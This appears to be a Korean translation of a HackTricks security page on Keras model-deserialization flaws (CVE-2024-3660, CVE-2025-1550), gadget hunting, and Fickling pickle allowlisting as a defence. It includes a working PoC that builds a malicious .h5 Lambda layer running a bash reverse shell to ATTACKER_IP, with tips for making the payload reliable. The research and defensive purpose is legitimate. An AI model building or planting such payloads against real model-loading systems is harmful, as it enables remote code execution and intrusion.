# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>Keras 모델 역직렬화 RCE 및 가젯 탐색

{{#include ../banners/hacktricks-training.md}}

이 페이지에서는 Keras 모델 역직렬화 파이프라인을 대상으로 한 실전 익스플로잇 기법을 요약하고, 네이티브 .keras 형식의 내부 구조와 공격 표면을 설명하며, 모델 파일 취약점(MFV)과 패치 이후에도 남아 있는 가젯을 찾기 위한 연구자용 도구 모음을 제공합니다.

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>.keras 모델 형식의 내부 구조

.keras 파일은 최소한 다음 항목을 포함하는 ZIP 아카이브입니다.<sup>[[1]](#references)</sup>
- metadata.json – 일반 정보(예: Keras 버전)
- config.json – 모델 아키텍처(주요 공격 표면)
- model.weights.h5 – HDF5 형식의 가중치

config.json은 재귀적 역직렬화를 주도합니다. Keras는 모듈을 가져오고, 클래스/함수를 확인한 다음, 공격자가 제어하는 딕셔너리에서 레이어/객체를 재구성합니다.<sup>[[1]](#references)</sup>

Dense 레이어 객체의 예시 코드:

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

역직렬화 과정은 다음을 수행합니다.<sup>[[1]](#references)</sup>
- module/class_name 키를 사용한 모듈 가져오기 및 심볼 확인
- 공격자가 제어하는 kwargs를 사용한 from_config(...) 호출 또는 생성자 호출
- 중첩 객체(활성화 함수, 초기화 함수, 제약 조건 등)로 재귀적으로 들어가기

과거에는 config.json을 조작하는 공격자가 다음 세 가지 원시 기능을 이용할 수 있었습니다.<sup>[[1]](#references)</sup>
- 가져올 모듈 제어
- 확인할 클래스/함수 제어
- 생성자/from_config에 전달되는 kwargs 제어

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – Lambda 레이어 바이트코드 RCE

근본 원인:
- 레거시 Lambda 역직렬화는 공격자가 제어하는 마샬링된 코드로부터 Python 함수를 재구성했습니다. `func_load()`는 페이로드를 base64 디코딩하고 `marshal.loads()`를 호출한 다음 `FunctionType`을 생성합니다. 이렇게 만들어진 함수의 바이트코드는 Lambda가 호출될 때 실행되며, 영향을 받는 2.13 이전 로더는 레거시 형식에 대해 안전 모드 검사를 적용하지 않았습니다.<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

네이티브 Keras v3 아카이브에서는 Lambda 함수가 `__lambda__` 객체로 표현되며, 이 객체의 `code` 필드에 base64로 인코딩된 마샬링 코드가 들어 있습니다.<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- 네이티브 Keras v3 형식에서는 기본적으로 `safe_mode=True`를 적용합니다. `Lambda`에 직렬화된 Python 람다를 사용하는 것은 차단되며, 사용자가 `safe_mode=False`로 명시적으로 비활성화해야 합니다. 이 보호 기능은 레거시 형식에는 같은 방식으로 적용되지 않습니다.<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- 레거시 형식(이전 HDF5 저장 파일)이나 오래된 코드베이스에서는 최신 검사가 적용되지 않을 수 있으므로, 피해자가 구형 로더를 사용할 경우 '다운그레이드' 유형의 공격이 여전히 가능할 수 있습니다.

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – Keras 3.0.0–3.8.x의 임의 모듈 가져오기

근본 원인:
- `_retrieve_class_or_fn`은 `config.json`의 공격자가 제어하는 모듈 문자열에 `importlib.import_module(module)`을 사용했습니다.
- 영향: 조작된 `.keras` 아카이브를 이용하면 `Model.load_model()`이 공격자가 선택한 Python 모듈과 함수를 가져오게 할 수 있습니다. 이때 가져오기 시점의 부작용과 공격자가 제어하는 인수가 발생하며, `safe_mode=True`로 설정해도 마찬가지입니다.<sup>[[1]](#references)[[4]](#references)</sup>

익스플로잇 아이디어:

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

보안 개선 사항(Keras ≥ 3.9):<sup>[[1]](#references)[[2]](#references)</sup>
- 모듈 허용 목록: 가져오기를 공식 생태계 모듈(keras, keras_hub, keras_cv, keras_nlp)로 제한
- 안전 모드 기본값: safe_mode=True는 안전하지 않은 Lambda 직렬화 함수의 로드를 차단합니다.
- 기본 유형 검사: 역직렬화된 객체는 예상 유형과 일치해야 합니다.

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>실제 악용: TensorFlow-Keras HDF5 (.h5) Lambda RCE

레거시 TensorFlow-Keras 배포 환경에서는 여전히 HDF5 모델 파일(`.h5`)을 허용할 수 있습니다. 공격자가 서버가 나중에 로드하거나 추론에 사용할 모델을 업로드할 수 있다면, 취약한 로더는 공격자가 제어하는 Python 코드가 포함된 Lambda 레이어를 역직렬화할 수 있으며, 이 코드는 애플리케이션의 모델 워크플로에서 실행될 수 있습니다.<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

대상이 모델을 호출할 때 역방향 셸을 실행하는 악성 .h5 파일을 만드는 최소 PoC:

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

참고 및 신뢰성 향상 팁:
- 트리거 지점은 형식과 워크플로에 따라 다릅니다. 참고한 글에서는 예측 중 페이로드가 두 번 실행되는 것을 확인했습니다. 부작용은 반복해서 발생할 수 있다고 가정하고, 페이로드를 멱등하게 만드세요.<sup>[[7]](#references)</sup>
- 버전 고정: 직렬화 불일치를 피하려면 대상의 TF/Keras/Python 버전에 맞추세요. 예를 들어 대상이 TensorFlow 2.13.1을 사용한다면 Python 3.8에서 아티팩트를 빌드하세요.<sup>[[7]](#references)</sup>
- 빠른 환경 재현:

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- 검증: os.system("ping -c 1 YOUR_IP") 같은 무해한 페이로드를 사용하면 역방향 셸로 전환하기 전에 실행 여부를 확인할 수 있습니다(예: tcpdump로 ICMP 패킷 관찰).<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>허용 목록 내 수정 후 가젯 표면

Keras 모듈 허용 목록과 안전 모드를 사용하더라도, 허용된 호출 가능 객체가 부작용을 일으킬 수 있습니다. 예를 들어 `keras.utils.get_file`은 URL에서 파일을 다운로드해 구성된 캐시 위치에 저장하므로 가젯 분석 대상이 될 수 있습니다.<sup>[[1]](#references)[[19]](#references)</sup>

Lambda 구성 후보(제어된 테스트에서 호출 시그니처를 검증하세요):

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

중요한 제한 사항:
- `Lambda.call()`은 모델 입력을 항상 첫 번째 위치 인수로 전달하고, 구성된 `arguments`는 키워드 인수로 전달합니다. `get_file`의 경우, 해당 위치 인수 값은 `fname`에 들어갑니다. 텐서와 경로가 일치하지 않으면 다운로드가 시작되기도 전에 이 후보가 실패할 수 있으므로, 반드시 작동하는 가젯이라고 보장할 수는 없습니다.<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>AI/ML 모델을 위한 ML 피클 가져오기 허용 목록(Fickling)

많은 AI/ML 모델 형식(PyTorch `.pt`/`.pth`/`.ckpt`, joblib/scikit-learn 아티팩트 및 기타 Python 네이티브 형식)에는 Python 피클 데이터가 포함됩니다. 앞서 설명한 레거시 Keras Lambda 경로는 대신 마샬링된 함수 바이트코드를 사용하므로, 별도의 역직렬화 위험입니다. 피클 연산 코드는 역직렬화 중 공격자가 제어하는 동작을 실행할 수 있으며, 여기에는 모델 변조나 RCE가 포함됩니다. 단순한 스캐너는 새롭거나 목록에 없는 위험한 가져오기를 놓칠 수 있습니다.<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

실용적인 페일 클로즈 방어책으로 Python의 피클 역직렬화기를 후킹해, 피클을 해제하는 동안 검토를 마친 무해한 ML 관련 가져오기만 허용할 수 있습니다. Trail of Bits의 Fickling은 이 정책을 구현하며, 공개 Hugging Face 피클 수천 개를 바탕으로 구축한 엄선된 ML 가져오기 허용 목록을 제공합니다.<sup>[[8]](#references)[[13]](#references)</sup>

“안전한” 가져오기에 대한 보안 모델(연구와 실무에서 얻은 직관을 정리한 내용): 피클에서 사용하는 가져온 기호는 다음 조건을 모두 충족해야 합니다.<sup>[[8]](#references)</sup>
- 코드를 실행하거나 실행을 유발하지 않아야 함(컴파일된/소스 코드 객체, 셸 명령 실행, 훅 등 금지)
- 임의의 속성이나 항목을 가져오거나 설정하지 않아야 함
- 피클 VM에서 다른 Python 객체를 가져오거나 이에 대한 참조를 얻지 않아야 함
- 간접적인 경우를 포함해 어떤 2차 역직렬화기도 트리거하지 않아야 함(예: marshal, 중첩된 피클)

프로세스 시작 시 가능한 한 일찍 Fickling 보호 기능을 활성화하여, 프레임워크가 수행하는 모든 피클 로드(torch.load, joblib.load 등)를 검사하도록 합니다.<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

운영 팁:
- 필요한 경우 훅을 일시적으로 비활성화했다가 다시 활성화할 수 있습니다.<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- 정상임이 확인된 모델이 차단되면, 기호를 검토한 후 환경에 맞게 허용 목록을 확장합니다.<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- Fickling은 더 세밀하게 제어하고 싶을 때 사용할 수 있는 범용 런타임 가드도 제공합니다.<sup>[[9]](#references)</sup>
  - fickling.always_check_safety()로 모든 pickle.load() 검사 강제 적용
  - 범위를 지정해 적용하려면 with fickling.check_safety() 사용
  - 일회성 검사에는 fickling.load(path) / fickling.is_likely_safe(path) 사용

- 가능하면 피클이 아닌 모델 형식(예: SafeTensors)을 사용하세요.<sup>[[15]](#references)</sup> 피클을 받아들여야 한다면, 최소 권한으로 네트워크 송신을 차단한 상태에서 로더를 실행하고 허용 목록을 적용하세요.

이 허용 목록 우선 전략은 일반적인 ML 피클 익스플로잇 경로를 차단하면서도 높은 호환성을 유지한다는 점이 입증되었습니다. ToB의 벤치마크에서 Fickling은 합성 악성 파일을 100% 탐지했으며, Hugging Face 인기 저장소의 정상 파일은 약 99% 허용했습니다.<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>연구자용 도구 모음

1) 허용된 모듈에서 가젯을 체계적으로 탐색

keras, keras_nlp, keras_cv, keras_hub 전반의 후보 호출 가능 항목을 열거하고 파일/네트워크/프로세스/환경에 부작용을 일으키는 항목을 우선적으로 살펴봅니다.<sup>[[1]](#references)</sup>

<details>
<summary>허용 목록에 포함된 Keras 모듈에서 잠재적으로 위험한 호출 가능 항목 열거</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) 직접 역직렬화 테스트(.keras 아카이브 불필요)

조작된 딕셔너리를 Keras 역직렬화기에 직접 전달하여 허용되는 매개변수를 파악하고 부작용을 관찰합니다.<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) 버전 및 형식 교차 탐색

Keras는 코드베이스/시대에 따라 보호 장치와 형식이 다른 여러 버전으로 존재합니다.<sup>[[1]](#references)</sup>
- TensorFlow 기본 제공 Keras: tensorflow/python/keras(레거시, 삭제 예정)
- tf-keras: 별도로 유지 관리됨
- 멀티 백엔드 Keras 3(공식): 네이티브 .keras 형식 도입

코드베이스와 형식(.keras 및 레거시 HDF5) 전반에서 테스트를 반복하여 회귀나 누락된 보호 장치를 찾아냅니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Keras 모델 역직렬화 취약점 추적(huntr 블로그)](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [Keras PR #20751 – 직렬화 검사 추가](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 – Keras Lambda 역직렬화 RCE](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 – Keras 임의 모듈 가져오기(≤ 3.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [huntr 보고서 – 임의 가져오기 #1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [huntr 보고서 – 임의 가져오기 #2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial – TensorFlow .h5 Lambda RCE로 루트 권한 획득](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Trail of Bits 블로그 – Fickling의 새로운 AI/ML 피클 파일 스캐너](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling – AI/ML 환경 보호(README)](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Fickling 피클 스캔 벤치마크 코퍼스](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Sleepy Pickle 공격 배경](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [SafeTensors 프로젝트](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 – Keras 2 Lambda 레이어 임의 코드 삽입 허용](https://kb.cert.org/vuls/id/253266)
- [17] [Keras Lambda 레이어 소스(v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Keras Python 유틸리티 소스(v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [Keras `get_file` API](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
